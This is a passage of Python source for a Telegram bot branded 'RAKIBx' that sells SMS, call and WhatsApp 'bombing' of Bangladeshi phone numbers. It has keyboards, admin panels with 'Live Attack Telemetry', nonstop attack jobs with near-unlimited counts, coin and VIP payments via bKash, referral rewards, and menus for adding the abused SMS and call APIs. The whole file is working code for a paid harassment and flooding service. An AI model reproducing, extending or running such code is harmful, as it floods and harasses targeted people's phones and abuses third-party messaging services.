    if raw.lower() in ("/menu", "menu"):
        return "open_menu"
    labels = get_labels()
    for action_key, lbl_val in labels.items():
        if raw == (lbl_val or "").strip():
            return action_key

    norm = re.sub(r"[^a-z0-9]+", " ", raw.lower()).strip()
    keyword_map = [
        ("all in one", "all_in_one"),
        ("whatsapp", "wa"),
        ("wa", "wa"),
        ("custom sms", "custom_sms"),
        ("custom", "custom_sms"),
        ("sms", "sms"),
        ("call", "call"),
        ("bonus", "bonus"),
        ("profile", "profile"),
        ("buy", "buy"),
        ("vip", "buy"),
        ("refer", "refer"),
        ("redeem", "redeem"),
        ("contact", "support"),
    ]
    for kw, act in keyword_map:
        if re.search(rf"\b{re.escape(kw)}\b", norm):
            return act
    return None


def four_dot_keyboard() -> ReplyKeyboardMarkup:
    labels = get_labels()
    return ReplyKeyboardMarkup(
        [
            [KeyboardButton(labels["all_in_one"])],
            [KeyboardButton(labels["call"]), KeyboardButton(labels["sms"])],
            [KeyboardButton(labels["custom_sms"]), KeyboardButton(labels["wa"])],
            [KeyboardButton(labels["bonus"]), KeyboardButton(labels["profile"])],
            [KeyboardButton(labels["support"]), KeyboardButton(labels["redeem"])],
        ],
        resize_keyboard=True,
        is_persistent=True,
        input_field_placeholder=f"☠️ {name_design('Send 11-digit target or tap module')}..."
    )


def admin_keyboard(tick: int | None = None):
    t = get_anim_tick() if tick is None else int(tick)
    b1, b2, b3, b4 = _rotating_emojis(t, 4)
    max_lim = setting("max_request_limit", "50000")
    req_mode = setting("request_mode", "user").lower()
    fixed_cnt = setting("fixed_request_count", "500")
    status = setting("bot_status", "on").upper()
    init_c = get_initial_coins()
    bon_c = get_bonus_coins()
    atk_cost = get_bombing_cost()
    active_n = len(ACTIVE_TASKS)
    free_tag = f"{b1} {name_design('FREE ALL')}: ON" if is_free_all_enabled() else f"{b1} {name_design('Everyone Free')}"
    mode_label = name_design("Custom Count") if req_mode == "user" else f"{name_design('Fixed')} ({fixed_cnt})"

    return InlineKeyboardMarkup([
        [InlineKeyboardButton(f"{b2} {name_design('ALL IN ONE (NONSTOP)')} [{active_n}]", callback_data="adm:run_all_in_one")],
        [InlineKeyboardButton(f"{b1} {name_design('Send /start')}", callback_data="adm:send_start_user"),
         InlineKeyboardButton(f"{b3} {name_design('Users')}", callback_data="adm:user_list"),
         InlineKeyboardButton(f"{b4} {name_design('Gift')}", callback_data="adm:rakib_gift")],
        [InlineKeyboardButton(free_tag, callback_data="adm:free_all_mode"),
         InlineKeyboardButton(f"{b2} {name_design('Bot')}: {status}", callback_data="adm:toggle_bot")],
        [InlineKeyboardButton(f"{b3} {name_design('Coins')} ({init_c}|{bon_c}|-{atk_cost})", callback_data="adm:coin_rules"),
         InlineKeyboardButton(f"{b4} {name_design('Live Watch')}", callback_data="adm:live_logs")],
        [InlineKeyboardButton(f"{b1} {name_design('Fix & Check')}", callback_data="adm:sys_fixer"),
         InlineKeyboardButton(f"{b2} {name_design('API Tester')}", callback_data="adm:api_tester"),
         InlineKeyboardButton(f"{b3} {name_design('Genie Lab')}", callback_data="adm:genie_lab")],
        [InlineKeyboardButton(f"{b4} {name_design('Mode')}: {mode_label}", callback_data="adm:toggle_mode"),
         InlineKeyboardButton(f"{b1} {name_design('Fixed')} ({fixed_cnt})", callback_data="adm:set_fixed"),
         InlineKeyboardButton(f"{b2} {name_design('Max')} ({max_lim})", callback_data="adm:set_limit")],
        [InlineKeyboardButton(f"{b3} {name_design('Call')}", callback_data="adm:run_call"),
         InlineKeyboardButton(f"{b4} {name_design('SMS')}", callback_data="adm:run_sms"),
         InlineKeyboardButton(f"{b1} {name_design('Custom SMS')}", callback_data="adm:run_custom_sms"),
         InlineKeyboardButton(f"{b2} {name_design('WA')}", callback_data="adm:run_wa")],
        [InlineKeyboardButton(f"{b3} {name_design('SMS APIs')}", callback_data="adm:sms_apis"),
         InlineKeyboardButton(f"{b4} {name_design('Call APIs')}", callback_data="adm:call_apis"),
         InlineKeyboardButton(f"{b1} {name_design('Custom APIs')}", callback_data="adm:custom_sms_apis")],
        [InlineKeyboardButton(f"{b2} {name_design('Welcome')}", callback_data="adm:set_welcome"),
         InlineKeyboardButton(f"{b3} {name_design('Buttons')}", callback_data="adm:labels"),
         InlineKeyboardButton(f"{b4} {name_design('Broadcast')}", callback_data="adm:broadcast")],
        [InlineKeyboardButton(f"{b1} {name_design('Protect')}", callback_data="adm:protect_nums"),
         InlineKeyboardButton(f"{b2} {name_design('Codes')}", callback_data="adm:codes"),
         InlineKeyboardButton(f"{b3} {name_design('Logs')}", callback_data="adm:logs"),
         InlineKeyboardButton(f"{b4} {name_design('Refresh')}", callback_data="adm:home")],
    ])


def _format_admin_panel_header(tick: int | None = None) -> str:
    t = get_anim_tick() if tick is None else int(tick)
    status = setting("bot_status", "on").upper()
    mode = setting("request_mode", "user").lower()
    mode_disp = "CUSTOM" if mode == "user" else "FIXED"
    fixed_cnt = setting("fixed_request_count", "500")
    max_lim = setting("max_request_limit", "50000")
    free_disp = "FREE ALL (0)" if is_free_all_enabled() else f"-{get_bombing_cost()}"
    prot_cnt = len(get_protected_numbers())
    active_jobs = []
    for j_uid, meta in BACKGROUND_JOB_META.items():
        active_jobs.append(
            f"◈ `{meta.get('mode')}` -> `{meta.get('phone')}` | "
            f"🔥 `{meta.get('fired', 0)}` | 💥 `{meta.get('success', 0)}` | 🩸 `IP:{TOTAL_IP_SWITCHES}`"
        )
    jobs_block = ("\n**⚡ Live Attack Telemetry:**\n" + "\n".join(active_jobs[:4])) if active_jobs else ""
    return (
        f"{build_dangerous_header('RAKIBx ADMIN OVERLORD', tick=t)}\n"
        f"🕒 `{datetime.now().strftime('%H:%M:%S')}` | ☠️ **{name_design('Jobs')}:** `{len(ACTIVE_TASKS)}` | 🔥 **{name_design('Vault')}:** `{prot_cnt}`\n"
        f"💥 **{name_design('Bot')}:** **{status}** | 🔁 **{name_design('Mode')}:** **{mode_disp}** (`{fixed_cnt}` / Max `{max_lim}`)\n"
        f"🩸 **{name_design('Coins')}:** Start `{get_initial_coins()}` | Bonus `+{get_bonus_coins()}` | Cost `{free_disp}`"
        f"{jobs_block}"
    )


async def _admin_live_ticker_loop():
    """Updates admin panels every second, including live telemetry during active attacks."""
    while True:
        await asyncio.sleep(1.0)
        if not GLOBAL_ADMIN_APPLICATION or not ACTIVE_ADMIN_LIVE_CARDS:
            continue
        t = get_anim_tick()
        new_text = _format_admin_panel_header(tick=t)
        new_kb = admin_keyboard(tick=t)
        for key, old_txt in list(ACTIVE_ADMIN_LIVE_CARDS.items()):
            chat_id, msg_id = key
            if new_text == old_txt:
                continue
            try:
                await GLOBAL_ADMIN_APPLICATION.bot.edit_message_text(
                    chat_id=chat_id,
                    message_id=msg_id,
                    text=new_text,
                    reply_markup=new_kb,
                    parse_mode="Markdown"
                )
                ACTIVE_ADMIN_LIVE_CARDS[key] = new_text
            except Exception:
                pass


def coin_rules_keyboard():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton(f"🩸 {name_design('Set Start Coin')}", callback_data="coinrule:set_start"),
         InlineKeyboardButton(f"💥 {name_design('Set Bonus Coin')}", callback_data="coinrule:set_bonus")],
        [InlineKeyboardButton(f"⚔️ {name_design('Set Attack Cost')}", callback_data="coinrule:set_cost"),
         InlineKeyboardButton(f"⏰ {name_design('Set Bonus Hours')}", callback_data="coinrule:set_hours")],
        [InlineKeyboardButton(f"🔥 {name_design('Reset Default')}", callback_data="coinrule:reset")],
        [InlineKeyboardButton(f"⬅️ {name_design('Admin Menu')}", callback_data="adm:home")],
    ])


def labels_keyboard():
    labels = get_labels()
    return InlineKeyboardMarkup([
        [InlineKeyboardButton(f"AIO: {labels['all_in_one']}", callback_data="editlbl:all_in_one"),
         InlineKeyboardButton(f"Call: {labels['call']}", callback_data="editlbl:call")],
        [InlineKeyboardButton(f"SMS: {labels['sms']}", callback_data="editlbl:sms"),
         InlineKeyboardButton(f"Custom: {labels['custom_sms']}", callback_data="editlbl:custom_sms")],
        [InlineKeyboardButton(f"WA: {labels['wa']}", callback_data="editlbl:wa"),
         InlineKeyboardButton(f"Bonus: {labels['bonus']}", callback_data="editlbl:bonus")],
        [InlineKeyboardButton(f"Profile: {labels['profile']}", callback_data="editlbl:profile"),
         InlineKeyboardButton(f"VIP: {labels['buy']}", callback_data="editlbl:buy")],
        [InlineKeyboardButton(f"Refer: {labels['refer']}", callback_data="editlbl:refer"),
         InlineKeyboardButton(f"Redeem: {labels['redeem']}", callback_data="editlbl:redeem")],
        [InlineKeyboardButton(f"Contact: {labels['support']}", callback_data="editlbl:support"),
         InlineKeyboardButton(f"🗑️ {name_design('Reset All')}", callback_data="resetlbl:all")],
        [InlineKeyboardButton(f"⬅️ {name_design('Admin Menu')}", callback_data="adm:home")],
    ])


def _build_api_manager_payload(table: str, title: str, add_cb: str, default_cnt: int) -> tuple[str, InlineKeyboardMarkup]:
    with db() as c:
        rows = c.execute(f"SELECT id, name, spec_json, enabled FROM {table} ORDER BY id DESC").fetchall()
    lines = [
        build_dangerous_header(title),
        f"☠️ **{name_design('Added Box')}:** `{len(rows)}` | ⚔️ **{name_design('Core')}:** `{default_cnt}`\n"
    ]
    kb = []
    for r in rows:
        lines.append(f"◈ `#{r['id']}` 🔥 `{r['name']}`")
        kb.append([InlineKeyboardButton(f"🗑️ {name_design('Remove')} #{r['id']}", callback_data=f"delapi:{table}:{r['id']}")])
    kb.append([InlineKeyboardButton(f"⚡ {name_design('Add API to Box')}", callback_data=add_cb)])
    kb.append([InlineKeyboardButton(f"⬅️ {name_design('Admin Menu')}", callback_data="adm:home")])
    return "\n".join(lines)[:4000], InlineKeyboardMarkup(kb)


def _build_call_api_payload() -> tuple[str, InlineKeyboardMarkup]:
    with db() as c:
        rows = c.execute("SELECT id, url, enabled FROM call_apis ORDER BY id DESC").fetchall()
    lines = [
        build_dangerous_header("CALL API BOX"),
        f"☠️ **{name_design('Added Box')}:** `{len(rows)}` | ⚔️ **{name_design('Core')}:** `{len(BUILTIN_CALL_URLS)}`\n"
    ]
    kb = []
    for r in rows:
        lines.append(f"◈ `#{r['id']}` 🔥 `{r['url'][:50]}`")
        kb.append([InlineKeyboardButton(f"🗑️ {name_design('Remove Call')} #{r['id']}", callback_data=f"delcall:{r['id']}")])
    kb.append([InlineKeyboardButton(f"⚡ {name_design('Add Call API')}", callback_data="addcallapi:start")])
    kb.append([InlineKeyboardButton(f"⬅️ {name_design('Admin Menu')}", callback_data="adm:home")])
    return "\n".join(lines)[:4000], InlineKeyboardMarkup(kb)


def _build_protect_nums_payload() -> tuple[str, InlineKeyboardMarkup]:
    nums = get_protected_numbers()
    lines = [
        build_dangerous_header("PROTECT VAULT"),
        f"⚔️ **{name_design('Protected Count')}:** `{len(nums)}`\n"
    ]
    kb = []
    for idx, num in enumerate(nums, 1):
        lines.append(f"◈ #{idx} ⚔️ `{num}` — **{name_design('IMMUNE')}**")
        kb.append([InlineKeyboardButton(f"🗑️ {name_design('Remove')} {num}", callback_data=f"delprot:{num}")])
    kb.append([InlineKeyboardButton(f"⚡ {name_design('Add Protect Number')}", callback_data="addprot:start")])
    kb.append([InlineKeyboardButton(f"⬅️ {name_design('Admin Menu')}", callback_data="adm:home")])
    return "\n".join(lines)[:4000], InlineKeyboardMarkup(kb)


def _build_redeem_codes_payload() -> tuple[str, InlineKeyboardMarkup]:
    with db() as c:
        codes = c.execute("SELECT code, credits, max_uses, used_count, enabled FROM redeem_codes ORDER BY rowid DESC").fetchall()
    lines = [build_dangerous_header("REDEEM CODE BOX") + "\n"]
    kb = []
    for r in codes:
        lines.append(f"◈ 🔥 `{r['code']}` `+{r['credits']}` ({r['used_count']}/{r['max_uses']})")
        kb.append([InlineKeyboardButton(f"🗑️ {name_design('Remove')} {r['code']}", callback_data=f"delrc:{r['code']}")])
    kb.append([InlineKeyboardButton(f"⚡ {name_design('Add Redeem Code')}", callback_data="addrc:start")])
    kb.append([InlineKeyboardButton(f"⬅️ {name_design('Admin Menu')}", callback_data="adm:home")])
    return "\n".join(lines)[:4000], InlineKeyboardMarkup(kb)


def is_user_bot_disabled(uid: int) -> bool:
    return setting("bot_status", "on").lower() == "off" and not is_admin(uid)


async def _configure_user_bot_menu_button(app: Application):
    try:
        await app.bot.set_chat_menu_button(menu_button=MenuButtonDefault())
    except Exception as e:
        record_runtime_log("WARN", f"Menu button reset error: {e}")


async def _handle_bonus_claim(uid: int, tg_user, message):
    ensure_user(tg_user)
    row = get_user(uid)
    bonus_amt = get_bonus_coins()
    bonus_hrs = get_bonus_hours()
    now = datetime.now(timezone.utc)

    if row and row["last_bonus"]:
        try:
            last_dt = datetime.fromisoformat(row["last_bonus"])
            if last_dt.tzinfo is None:
                last_dt = last_dt.replace(tzinfo=timezone.utc)
            elapsed = now - last_dt
            cooldown = timedelta(hours=bonus_hrs)
            if elapsed < cooldown:
                rem = cooldown - elapsed
                total_sec = max(1, int(rem.total_seconds()))
                h, r_sec = divmod(total_sec, 3600)
                mins = r_sec // 60
                secs = r_sec % 60
                return await message.reply_text(
                    f"{build_dangerous_header('BONUS COOLDOWN')}\n"
                    f"🕒 **{name_design('Next Drop')}:** `{h}h {mins}m {secs}s`\n"
                    f"🩸 **{name_design('Wallet')}:** **{int(row['credits'])} {name_design('Coins')}**",
                    reply_markup=four_dot_keyboard(),
                    parse_mode="Markdown"
                )
        except Exception:
            pass

    with db() as con:
        con.execute(
            "UPDATE users SET credits = COALESCE(credits, 0) + ?, last_bonus = ? WHERE user_id = ?",
            (bonus_amt, now.isoformat(), uid)
        )
        con.commit()

    upd = get_user(uid)
    new_coins = int(upd["credits"]) if upd else bonus_amt
    return await message.reply_text(
        f"{build_dangerous_header('DAILY DROP CLAIMED')}\n"
        f"💥 **{name_design('Reward')}:** `+{bonus_amt} {name_design('Coins')}`\n"
        f"🩸 **{name_design('Wallet')}:** **{new_coins} {name_design('Coins')}**",
        reply_markup=four_dot_keyboard(),
        parse_mode="Markdown"
    )


async def _trigger_user_action(action: str, uid: int, tg_user, chat_id: int, app: Application, message):
    ud = app.user_data[uid]
    for k in ("selected_bomber_mode", "awaiting_phone", "awaiting_custom_msg", "awaiting_count", "target_phone", "custom_sms_input", "awaiting_redeem"):
        ud.pop(k, None)

    if action == "bonus":
        return await _handle_bonus_claim(uid, tg_user, message)

    ensure_user(tg_user, grant_start_if_empty=True)
    row = get_user(uid)
    cur_coins = int(row["credits"]) if row and row["credits"] is not None else 0
    cost = get_bombing_cost()

    if action == "open_menu":
        return await message.reply_text(
            f"{build_dangerous_header('RAKIBx CONTROL DECK')}\n"
            f"🩸 **{name_design('Wallet')}:** **{cur_coins} {name_design('Coins')}**",
            reply_markup=four_dot_keyboard(),
            parse_mode="Markdown"
        )

    if action in ("all_in_one", "call", "sms", "custom_sms", "wa"):
        if not is_admin(uid) and cost > 0 and cur_coins < cost:
            return await message.reply_text(
                get_no_coin_message(),
                reply_markup=four_dot_keyboard(),
                parse_mode="Markdown"
            )
        mode_map = {
            "all_in_one": ("ALL_IN_ONE", "ALL IN ONE (CALL+SMS)"),
            "call": ("CALL", "CALL BLAST"),
            "sms": ("SMS", "SMS BLAST"),
            "custom_sms": ("CUSTOM_SMS", "CUSTOM SMS (1X)"),
            "wa": ("WA", "WA BLAST"),
        }
        m_val, head_txt = mode_map[action]
        ud["selected_bomber_mode"] = m_val
        ud["awaiting_phone"] = True
        return await message.reply_text(
            f"{build_dangerous_header(head_txt)}\n"
            f"☠️ **{name_design('Send 11-digit target')}** (e.g. `01712345678`):",
            reply_markup=four_dot_keyboard(),
            parse_mode="Markdown"
        )

    if action == "profile":
        is_vip = has_active_sub(row)
        return await message.reply_text(
            f"{build_dangerous_header('OPERATOR PROFILE')}\n"
            f"☠️ **{name_design('UID')}:** `{uid}`\n"
            f"🩸 **{name_design('Coins')}:** **{cur_coins}**\n"
            f"⚔️ **{name_design('Cost')}:** **{'FREE (0)' if cost == 0 else f'-{cost} Coin'}**\n"
            f"🔥 **{name_design('VIP')}:** **{'ACTIVE' if is_vip else 'STANDARD'}**",
            reply_markup=four_dot_keyboard(),
            parse_mode="Markdown"
        )

    if action == "buy":
        kb = [[InlineKeyboardButton(f"{p['name']} — {p['price']} (+{p['bonus_coins']})", callback_data=f"user:buy_pkg:{p['id']}")] for p in SUBSCRIPTION_PACKAGES]
        return await message.reply_text(
            f"{build_dangerous_header('VIP SUBSCRIPTION')}\n"
            f"🩸 **{name_design('bKash')}:** `{BKASH_NUMBER}`",
            reply_markup=InlineKeyboardMarkup(kb),
            parse_mode="Markdown"
        )

    if action == "refer":
        bot_info = await app.bot.get_me()
        return await message.reply_text(
            f"{build_dangerous_header('REFER & EARN')}\n"
            f"💥 **{name_design('Reward')}:** `+{REFERRAL_CREDITS} {name_design('Coins')}`\n`https://t.me/{bot_info.username}?start=ref{uid}`",
            reply_markup=four_dot_keyboard(),
            parse_mode="Markdown"
        )

    if action == "redeem":
        ud["awaiting_redeem"] = True
        return await message.reply_text(f"🎟️ **{name_design('Send Redeem Code')}:**", reply_markup=four_dot_keyboard(), parse_mode="Markdown")

    if action == "support":
        kb = InlineKeyboardMarkup([[InlineKeyboardButton(f"🎵 {name_design('Contact on TikTok')}", url=SUPPORT_TIKTOK_URL)]])
        return await message.reply_text(
            f"{build_dangerous_header('CONTACT & SUPPORT')}\n"
            f"🎵 **{name_design('TikTok')}:** {SUPPORT_TIKTOK_URL}\n"
            f"💬 **{name_design('Telegram')}:** {SUPPORT_TG}\n"
            f"📱 **{name_design('WhatsApp')}:** `{SUPPORT_WA}`",
            reply_markup=kb,
            parse_mode="Markdown"
        )


async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if is_banned(uid):
        return await update.message.reply_text(f"☠️ **{name_design('Access Denied (Banned)')}.**", reply_markup=ReplyKeyboardRemove(), parse_mode="Markdown")
    if is_user_bot_disabled(uid):
        return await update.message.reply_text(f"⛔ **{name_design('Bot Offline by Admin')}.**", reply_markup=ReplyKeyboardRemove(), parse_mode="Markdown")

    referred_by = None
    if context.args and context.args[0].startswith("ref") and context.args[0][3:].isdigit():
        referred_by = int(context.args[0][3:])
    ensure_user(update.effective_user, referred_by, grant_start_if_empty=True)
    context.user_data.clear()
    await _configure_user_bot_menu_button(context.application)

    row = get_user(uid)
    coins_now = int(row["credits"]) if row and row["credits"] is not None else get_initial_coins()
    free_banner = f"\n🔥 **{name_design('FREE ALL MODE')}:** `0 {name_design('Coin')}`!" if is_free_all_enabled() else ""
    await update.message.reply_text(
        f"{build_dangerous_header('RAKIBx CONTROL MATRIX')}\n{setting('welcome')}{free_banner}\n\n🩸 **{name_design('Coins')}:** **{coins_now}**",
        reply_markup=four_dot_keyboard(),
        parse_mode="Markdown"
    )


async def menu_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if is_banned(uid) or is_user_bot_disabled(uid):
        return
    ensure_user(update.effective_user, grant_start_if_empty=True)
    await _configure_user_bot_menu_button(context.application)
    row = get_user(uid)
    coins_now = int(row["credits"]) if row and row["credits"] is not None else 0
    await update.message.reply_text(
        f"{build_dangerous_header('RAKIBx CONTROL MATRIX')}\n🩸 **{name_design('Coins')}:** **{coins_now}**",
        reply_markup=four_dot_keyboard(),
        parse_mode="Markdown"
    )


async def admin_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return await update.message.reply_text(f"☠️ **{name_design('Restricted area')}.**", parse_mode="Markdown")
    context.user_data.pop("admin_action", None)
    t = get_anim_tick()
    txt = _format_admin_panel_header(tick=t)
    sent = await update.message.reply_text(txt, reply_markup=admin_keyboard(tick=t), parse_mode="Markdown")
    ACTIVE_ADMIN_LIVE_CARDS[(sent.chat_id, sent.message_id)] = txt


async def send_start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Admin command: /sendstart <user_id> to push /start to User Bot."""
    if not is_admin(update.effective_user.id):
        return
    if not context.args or not context.args[0].isdigit():
        return await update.message.reply_text(
            f"🚀 **{name_design('Usage')}:** `/sendstart <user_id>`",
            parse_mode="Markdown"
        )
    t_uid = int(context.args[0])
    ok, info = await send_start_to_user_bot(t_uid)
    icon = "🔥" if ok else "☠️"
    await update.message.reply_text(f"{icon} **{name_design('Result')}:** {info}", parse_mode="Markdown")


async def safe_edit_or_send(q, text, reply_markup=None):
    try:
        await q.edit_message_text(text[:4000], reply_markup=reply_markup, parse_mode="Markdown")
        ACTIVE_ADMIN_LIVE_CARDS[(q.message.chat_id, q.message.message_id)] = text[:4000]
    except Exception:
        try:
            sent = await q.message.reply_text(text[:4000], reply_markup=reply_markup, parse_mode="Markdown")
            ACTIVE_ADMIN_LIVE_CARDS[(sent.chat_id, sent.message_id)] = text[:4000]
        except Exception:
            pass


async def _execute_api_add_realtime(
    message,
    context: ContextTypes.DEFAULT_TYPE,
    uid: int,
    username: str,
    tbl: str,
    raw_code: str,
    override_phone: str | None = None
):
    test_phone = override_phone if (override_phone and is_valid_11_digit_bd(override_phone)) else DEFAULT_AUTO_TEST_PHONE
    ok, reason, fmt_code, specs, fixes = validate_api_code_strict(raw_code)
    if not ok:
        return await message.reply_text(f"☠️ {name_design(reason)}", reply_markup=admin_keyboard(), parse_mode="Markdown")

    rt_msg = await message.reply_text(
        _format_realtime_box("ANALYZING API", tbl, 0, test_phone, fmt_code, "Scanning & probing..."),
        parse_mode="Markdown"
    )
    added_c = 0
    for sp in specs:
        if _insert_unique_api(tbl, sp["name"], sp):
            added_c += 1

    test_results = []
    for sp in specs:
        r = await _test_single_api_spec_live(sp, test_phone, custom_msg="Rakibx Live Check")
        r["name"] = sp["name"]
        test_results.append(r)

    final_txt = _format_add_and_test_response(tbl, specs, fixes, fmt_code, added_c, test_results, test_phone)
    await push_admin_update_to_users(f"New `{tbl}` API added ({added_c})")
    try:
        await rt_msg.edit_text(final_txt, reply_markup=admin_keyboard(), parse_mode="Markdown")
    except Exception:
        await message.reply_text(final_txt, reply_markup=admin_keyboard(), parse_mode="Markdown")


async def _start_admin_attack_flow(message, context: ContextTypes.DEFAULT_TYPE, uid: int, username: str, phone: str, mode_val: str):
    if is_protected(phone):
        return await message.reply_text(
            f"⚔️ **{name_design('PROTECTED NUMBER BLOCKED')}!** `{phone}`",
            reply_markup=admin_keyboard(),
            parse_mode="Markdown"
        )
    target_bot = GLOBAL_USER_APPLICATION.bot if GLOBAL_USER_APPLICATION else message.get_bot()

    if mode_val == "ALL_IN_ONE":
        context.user_data.pop("admin_action", None)
        launch_detached_background_job(message.chat_id, phone, 999999999, uid, mode="ALL_IN_ONE", custom_msg="", username=username, bot_instance=target_bot, nonstop=True)
        return await message.reply_text(
            f"💣 **{name_design('ALL IN ONE NONSTOP LAUNCHED')}** -> `{phone}`",
            reply_markup=admin_keyboard(),
            parse_mode="Markdown"
        )

    if mode_val == "CUSTOM_SMS":
        context.user_data["admin_pending_phone"] = phone
        context.user_data["admin_pending_mode"] = mode_val
        context.user_data["admin_action"] = "admin_custom_sms_msg"
        return await message.reply_text(
            f"✉️ **{name_design('Send Custom SMS Message (1x)')}** `{phone}`:",
            parse_mode="Markdown"
        )

    req_mode = setting("request_mode", "user").lower()
    if req_mode == "set":
        cnt = max(1, int(setting("fixed_request_count", "500")))
        launch_detached_background_job(message.chat_id, phone, cnt, uid, mode=mode_val, custom_msg="", username=username, bot_instance=target_bot)
        return await message.reply_text(
            f"☠️ **{name_design('LAUNCHED')}** `{mode_val}` -> `{phone}` (**{cnt}x**)",
            reply_markup=admin_keyboard(),
            parse_mode="Markdown"
        )

    context.user_data["admin_pending_phone"] = phone
    context.user_data["admin_pending_mode"] = mode_val
    context.user_data["admin_action"] = "admin_custom_count"
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("⚡ 100x", callback_data=f"adm_quick_cnt:{phone}:{mode_val}:100"),
         InlineKeyboardButton("🔥 500x", callback_data=f"adm_quick_cnt:{phone}:{mode_val}:500"),
         InlineKeyboardButton("☠️ 2000x", callback_data=f"adm_quick_cnt:{phone}:{mode_val}:2000")],
        [InlineKeyboardButton(f"⬅️ {name_design('Admin Menu')}", callback_data="adm:home")]
    ])
    return await message.reply_text(
        f"☠️ **{name_design('Enter Count or Tap Preset')}** `{phone}` (`{mode_val}`):",
        reply_markup=kb,
        parse_mode="Markdown"
    )


async def _stop_user_active_run(uid: int) -> bool:
    if uid in ACTIVE_TASKS or uid in BACKGROUND_TASKS:
        CANCEL_REQUESTS.add(uid)
        await flush_api_request_logs(force=True)
        return True
    return False


async def callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    try:
        await q.answer("⚡", show_alert=False)
    except Exception:
        pass
    data = (q.data or "").strip()
    uid = q.from_user.id
    username = q.from_user.username or ""

    if data == "user:stop_task":
        stopped_now = await _stop_user_active_run(uid)
        if stopped_now:
            try:
                await q.edit_message_reply_markup(reply_markup=None)
            except Exception:
                pass
            return await q.message.reply_text(
                f"☠️ **{name_design('STOP SIGNAL SENT')}!**",
                reply_markup=four_dot_keyboard(),
                parse_mode="Markdown"
            )
        return await q.message.reply_text(
            f"⚡ **{name_design('No active run right now')}**.",
            reply_markup=four_dot_keyboard(),
            parse_mode="Markdown"
        )

    if data.startswith("usr_direct:"):
        _, m_val, phone_d = data.split(":", 2)
        if not is_valid_11_digit_bd(phone_d):
            return
        if is_protected(phone_d):
            return await q.message.reply_text(f"⚔️ **{name_design('This number is Protected')}!**", reply_markup=four_dot_keyboard(), parse_mode="Markdown")
        ud = context.user_data
        ud["selected_bomber_mode"] = m_val
        ud["target_phone"] = phone_d
        if m_val == "ALL_IN_ONE":
            ud.clear()
            return await _launch_user_bombing_with_token(q.message, context, uid, username, phone_d, 999999999, "ALL_IN_ONE", "", nonstop=True)
        if m_val == "CUSTOM_SMS":
            ud["awaiting_custom_msg"] = True
            return await q.message.reply_text(f"✉️ **{name_design('Type custom SMS (1x)')} `{phone_d}`:**", reply_markup=four_dot_keyboard(), parse_mode="Markdown")
        req_mode = setting("request_mode", "user").lower()
        max_lim = int(setting("max_request_limit", "50000"))
        if req_mode == "set":
            cnt = min(int(setting("fixed_request_count", "500")), max_lim if not is_admin(uid) else 10**7)
            ud.clear()
            return await _launch_user_bombing_with_token(q.message, context, uid, username, phone_d, cnt, m_val, "")
        ud["awaiting_count"] = True
        return await q.message.reply_text(f"☠️ **{name_design('How many cycles for')} `{phone_d}`?** ({name_design('Max')}: `{max_lim}`)", reply_markup=four_dot_keyboard(), parse_mode="Markdown")

    if data.startswith("usr:act:"):
        act_key = data.split(":", 2)[2]
        ensure_user(q.from_user, grant_start_if_empty=True)
        return await _trigger_user_action(act_key, uid, q.from_user, q.message.chat_id, context.application, q.message)

    if data.startswith("user:buy_pkg:"):
        pkg_id = data.split(":", 2)[2]
        pkg = next((p for p in SUBSCRIPTION_PACKAGES if p["id"] == pkg_id), None)
        if pkg:
            return await q.message.reply_text(
                f"⚔️ **{pkg['name']}** — **{pkg['price']}**\n🩸 bKash: `{BKASH_NUMBER}`\n☠️ UID: `{uid}` -> {SUPPORT_TG}",
                parse_mode="Markdown"
            )

    if not is_admin(uid):
        return await q.edit_message_text(f"☠️ **{name_design('Permission denied')}**.", parse_mode="Markdown")

    if data == "adm:send_start_user":
        context.user_data["admin_action"] = "send_start_to_uid"
        return await q.message.reply_text(
            f"🚀 **{name_design('Send User ID to push /start on User Bot')}:**",
            parse_mode="Markdown"
        )

    if data.startswith("usr_mgr:send_start:"):
        t_uid = int(data.split(":", 2)[2])
        ok, info = await send_start_to_user_bot(t_uid)
        icon = "🔥" if ok else "☠️"
        return await q.message.reply_text(f"{icon} **{info}**", parse_mode="Markdown")

    if data.startswith("adm_direct:"):
        _, m_val, phone_d = data.split(":", 2)
        return await _start_admin_attack_flow(q.message, context, uid, username, phone_d, m_val)

    if data.startswith("adm_quick_cnt:"):
        _, phone_d, m_val, cnt_s = data.split(":", 3)
        cnt = max(1, int(cnt_s))
        context.user_data.pop("admin_action", None)
        if is_protected(phone_d):
            return await q.message.reply_text(f"⚔️ **{name_design('Protected Number')} `{phone_d}`!**", reply_markup=admin_keyboard(), parse_mode="Markdown")
        target_bot = GLOBAL_USER_APPLICATION.bot if GLOBAL_USER_APPLICATION else q.message.get_bot()
        launch_detached_background_job(q.message.chat_id, phone_d, cnt, uid, mode=m_val, custom_msg="", username=username, bot_instance=target_bot)
        return await q.message.reply_text(f"☠️ **{name_design('LAUNCHED')}** `{m_val}` -> `{phone_d}` (**{cnt}x**)", reply_markup=admin_keyboard(), parse_mode="Markdown")

    if data == "adm:home":
        context.user_data.pop("admin_action", None)
        t = get_anim_tick()
        return await safe_edit_or_send(q, _format_admin_panel_header(tick=t), reply_markup=admin_keyboard(tick=t))

    if data == "adm:run_all_in_one":
        context.user_data["admin_action"] = "admin_all_in_one_phone"
        return await q.message.reply_text(f"💣 **{name_design('ALL IN ONE (NONSTOP)')}** — **{name_design('Send 11-digit number')}:**", parse_mode="Markdown")

    if data == "adm:user_list":
        context.user_data.pop("admin_action", None)
        txt, kb = _build_all_users_payload()
        return await safe_edit_or_send(q, txt, reply_markup=kb)

    if data == "adm:rakib_gift":
        context.user_data.pop("admin_action", None)
        txt, kb = _build_rakib_gift_payload()
        return await safe_edit_or_send(q, txt, reply_markup=kb)

    if data == "adm:free_all_mode":
        context.user_data.pop("admin_action", None)
        txt, kb = _build_free_all_payload()
        return await safe_edit_or_send(q, txt, reply_markup=kb)

    if data == "free_all:toggle":
        new_state = "off" if is_free_all_enabled() else "on"
        set_setting("free_all_mode", new_state)
        await push_admin_update_to_users(f"Free All Mode -> {new_state.upper()}")
        txt, kb = _build_free_all_payload()
        return await safe_edit_or_send(q, txt, reply_markup=kb)

